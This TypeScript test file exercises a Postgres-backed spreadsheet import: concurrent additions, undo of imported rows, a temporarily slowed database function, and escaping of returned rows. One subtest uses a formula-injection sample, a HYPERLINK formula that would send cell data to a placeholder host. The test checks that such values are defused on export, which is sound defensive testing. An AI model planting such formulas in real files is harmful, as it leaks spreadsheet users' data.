// postgres-suite: postgres-801 (estimate 90 s)
/**
 * EXCEL-IN-1: between the check and the yes other people go on working, and
 * other files come in: nothing is added twice, and a file takes back only what
 * it made. And the rows it gives back come in again as they were.
 */
import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import test from 'node:test';

import { physicalNameFor } from '../../packages/compiler/src/storage.js';
import { said } from '../helpers/file-import-world.js';
import {
  jobRelease,
  LANTERN,
  lanternPage,
  MAKER,
  of,
  sheet,
  VOYAGE,
  voyagePage,
  withFileJobs,
  type Page,
} from '../helpers/file-jobs-world.js';
import { workbook, type Cell } from '../helpers/workbook.js';

const BUILDER = of(VOYAGE, 'relation', 'builder');
const LIST = 'custom_lantern';
const HEAD: Cell[] = ['Code', 'Name', 'Price', 'Maker'];
const CAD = { 'currency-3': 'CAD' };
const column = (entity: string, name: string) =>
  physicalNameFor('column', of(entity, 'field', name));

test('what others do between the check and the yes', async (t) => {
  await withFileJobs(
    async (w) => {
      const add = async (
        entity: string,
        values: Record<string, string>,
        relations: Record<string, string> = {},
      ) => {
        const recordId = randomUUID();
        const made = await w.f.invoke(
          `${entity.split('.').at(-1)!}_create`,
          {
            recordId,
            legalEntityId: w.f.scope,
            values: Object.fromEntries(
              Object.entries(values).map(([name, value]) => [
                of(entity, 'field', name),
                value,
              ]),
            ),
            ...(Object.keys(relations).length && { relations }),
          },
          randomUUID(),
          'buyer',
        );
        assert.equal(made.outcome, 'succeeded');
        return recordId;
      };
      const makers = async (name: string) =>
        (await w.live(MAKER))
          .filter((row) => row[column(MAKER, 'name')] === name)
          .map((row) => String(row.record_id));
      const lanterns = async (mark: string) =>
        (await w.live(LANTERN))
          .filter((row) =>
            String(row[column(LANTERN, 'code')]).startsWith(mark),
          )
          .map((row) => ({
            name: String(row[column(LANTERN, 'name')]),
            maker: String(
              row[
                physicalNameFor(
                  'column',
                  of(LANTERN, 'relation', 'maker') + '/target-record-id',
                )
              ],
            ),
          }));
      const yes = async (page: Page) =>
        w.settle(LIST, await w.pressJob(LIST, page, 'begin'));
      const back = async (done: Page) =>
        said((await yes(await w.pressJob(LIST, done, 'undo'))).html);
      const review = (rows: readonly Cell[][]) =>
        w.review(LIST, sheet([HEAD, ...rows]), CAD);

      await t.test(
        'a maker that a colleague added meanwhile is used, and stays',
        async () => {
          const page = await review([
            ['A-1', 'One', { n: '1' }, 'Glow House'],
            ['A-2', 'Two', { n: '2' }, 'Glow House'],
          ]);
          assert.match(
            said(page.html),
            /New because a row names it: Maker 1 record/u,
          );
          const theirs = await add(MAKER, { name: 'Glow House' });
          const done = await yes(page);
          assert.match(said(done.html), /Saved: 2\. Not saved: 0\./u);
          assert.deepEqual(await makers('Glow House'), [theirs]);
          assert.deepEqual(
            (await lanterns('A-')).map(({ maker }) => maker),
            [theirs, theirs],
          );
          assert.match(await back(done), /Taken back: 2\. Stay: 0\./u);
          assert.deepEqual(await makers('Glow House'), [theirs]);
        },
      );

      await t.test(
        'a lantern that a colleague added meanwhile is not added again',
        async () => {
          const rows: Cell[][] = [['B-1', 'One', { n: '1' }, null]];
          await back(await yes(await review(rows)));
          const page = await review(rows);
          await add(LANTERN, { code: 'B-1', name: 'By hand' });
          const done = await yes(page);
          assert.match(said(done.html), /It was added since you read this/u);
          assert.deepEqual(
            (await lanterns('B-')).map(({ name }) => name),
            ['By hand'],
          );
        },
      );

      await t.test(
        'a maker that another file made does not hold up taking this one back',
        async () => {
          const first = await review([['C-1', 'One', { n: '1' }, 'Fen Lamps']]);
          const second = await review([
            ['C-2', 'Two', { n: '2' }, 'Fen Lamps'],
          ]);
          const [one, two] = [await yes(first), await yes(second)];
          const [maker] = await makers('Fen Lamps');
          assert.ok(maker);
          assert.match(await back(one), /Taken back: 1\. Stay: 0\./u);
          assert.match(await back(two), /Taken back: 1\. Stay: 0\./u);
          assert.deepEqual(await lanterns('C-'), []);
        },
      );

      await t.test(
        'a voyage added by hand is known by its number and its builder',
        async () => {
          const theirs = await add(MAKER, { name: 'Tern Yard' });
          await add(MAKER, { name: 'Heron Yard' });
          await add(VOYAGE, { number: 'V-1' }, { [BUILDER]: theirs });
          const list = 'custom_voyage';
          const page = await w.review(
            list,
            sheet([
              ['Number', 'Builder', 'Harbour'],
              ['V-1', 'Tern Yard', 'Northpoint'],
              ['V-1', 'Heron Yard', 'Northpoint'],
            ]),
          );
          assert.match(said(page.html), /New 1 record with 1 line/u);
          assert.match(
            said(page.html),
            /2 A record with this Number and Builder is there already/u,
          );
        },
      );

      await t.test(
        'many missing names come in also where a piece has no time left for its first row',
        async () => {
          const page = await review(
            Array.from({ length: 12 }, (_, at): Cell[] => [
              `N-${String(at)}`,
              'Lamp',
              { n: '1' },
              `New maker ${String(at)}`,
            ]),
          );
          // A slow server: a piece has its rows when its second is over.
          const take =
            'platform.bulk_job_take(uuid,uuid,boolean,integer,integer)';
          const { rows } = await w.f.pool.query<{ is: string }>(
            'SELECT pg_get_functiondef($1::regprocedure) AS is',
            [take],
          );
          const slow = rows[0]!.is.replace(
            /\bBEGIN\b/u,
            'BEGIN PERFORM pg_sleep(1.1);',
          );
          assert.notEqual(slow, rows[0]!.is);
          await w.f.pool.query(slow);
          try {
            let now = await w.pressJob(LIST, page, 'begin');
            for (
              let looks = 0;
              looks < 12 && /data-import-standing="running"/u.test(now.html);
              looks++
            )
              now = await w.look(LIST, page.jobId);
            assert.match(said(now.html), /Saved: 12\. Not saved: 0\./u);
          } finally {
            await w.f.pool.query(rows[0]!.is);
          }
          const made = await lanterns('N-');
          assert.equal(new Set(made.map(({ maker }) => maker)).size, 12);
          for (let at = 0; at < 12; at++)
            assert.equal((await makers(`New maker ${String(at)}`)).length, 1);
        },
      );

      await t.test(
        'rows that are given back run nothing in a spreadsheet, and come in as they were',
        async () => {
          const link = '=HYPERLINK("http://example.test/?"&A2,"open")';
          const page = await review([
            ['+1 555 0100', link, { n: '-5.25' }, 'Nobody At All, Twice'],
            // One apostrophe before such a sign is the quoting of a file that
            // was given back, so words that really begin with one have two.
            ['D-2', "''=kept", { e: '#N/A' }, null],
            ['+1 555 0101', '@home', { e: '#N/A' }, null],
          ]);
          const { text } = w.givenBack(page.html);
          assert.doesNotMatch(text, /"[=+@]/u);
          assert.match(text, /"'\+1 555 0101","'@home"/u);
          const lines = text.replaceAll('#N/A', '7').replace(/^\uFEFF/u, '');
          const again = await w.upload(
            LIST,
            Buffer.from(lines),
            'to correct.csv',
          );
          const checked = await w.settle(
            LIST,
            await w.postForm(LIST, { ...w.columnsOf(again.html), ...CAD }),
          );
          await yes(checked);
          const codes = (await w.live(LANTERN)).map((row) => [
            row[column(LANTERN, 'code')],
            row[column(LANTERN, 'name')],
          ]);
          for (const row of [
            ['+1 555 0101', '@home'],
            ['D-2', "'=kept"],
          ])
            assert.ok(
              codes.some((one) => String(one) === String(row)),
              `${String(row)}: ${JSON.stringify(codes)}`,
            );
          // The same rows, saved as a workbook by the spreadsheet.
          const cells = [
            ['Code', 'Name', 'Price', 'Maker', 'Why it was not saved'],
            ["'+1 555 0102", `'${link}`, { n: '3' }, null, 'Price: wrong'],
          ] as Cell[][];
          const read = await w.upload(LIST, workbook(sheet(cells)));
          await yes(
            await w.settle(
              LIST,
              await w.postForm(LIST, { ...w.columnsOf(read.html), ...CAD }),
            ),
          );
          assert.deepEqual(
            (await w.live(LANTERN))
              .filter((row) =>
                /0102$/u.test(String(row[column(LANTERN, 'code')])),
              )
              .map((row) => [
                row[column(LANTERN, 'code')],
                row[column(LANTERN, 'name')],
              ]),
            [['+1 555 0102', link]],
          );
          // Somebody deleted the column of reasons first.
          const without = [
            ['Code', 'Name', 'Price'],
            ["'+1 555 0103", "'@home", { n: '3' }],
          ] as Cell[][];
          const plain = await w.upload(LIST, workbook(sheet(without)));
          await yes(
            await w.settle(
              LIST,
              await w.postForm(LIST, { ...w.columnsOf(plain.html), ...CAD }),
            ),
          );
          const csv = await w.upload(
            LIST,
            Buffer.from("Code,Name,Price\n'+1 555 0104,'@home,3\n"),
            'to correct.csv',
          );
          await yes(
            await w.settle(
              LIST,
              await w.postForm(LIST, { ...w.columnsOf(csv.html), ...CAD }),
            ),
          );
          assert.deepEqual(
            (await w.live(LANTERN))
              .filter((row) =>
                /010[34]$/u.test(String(row[column(LANTERN, 'code')])),
              )
              .map(
                (row) =>
                  `${String(row[column(LANTERN, 'code')])} ${String(row[column(LANTERN, 'name')])}`,
              )
              .sort(),
            ['+1 555 0103 @home', '+1 555 0104 @home'],
          );
        },
      );
    },
    jobRelease([
      lanternPage({
        same: [of(LANTERN, 'field', 'code')],
        ifSame: 'replace',
        makeMissing: [of(LANTERN, 'relation', 'maker')],
      }),
      {
        kind: 'addLink',
        entity: VOYAGE,
        label: 'Builder',
        target: MAKER,
        required: false,
      },
      voyagePage({ same: [of(VOYAGE, 'field', 'number'), BUILDER] }),
    ]),
  );
});
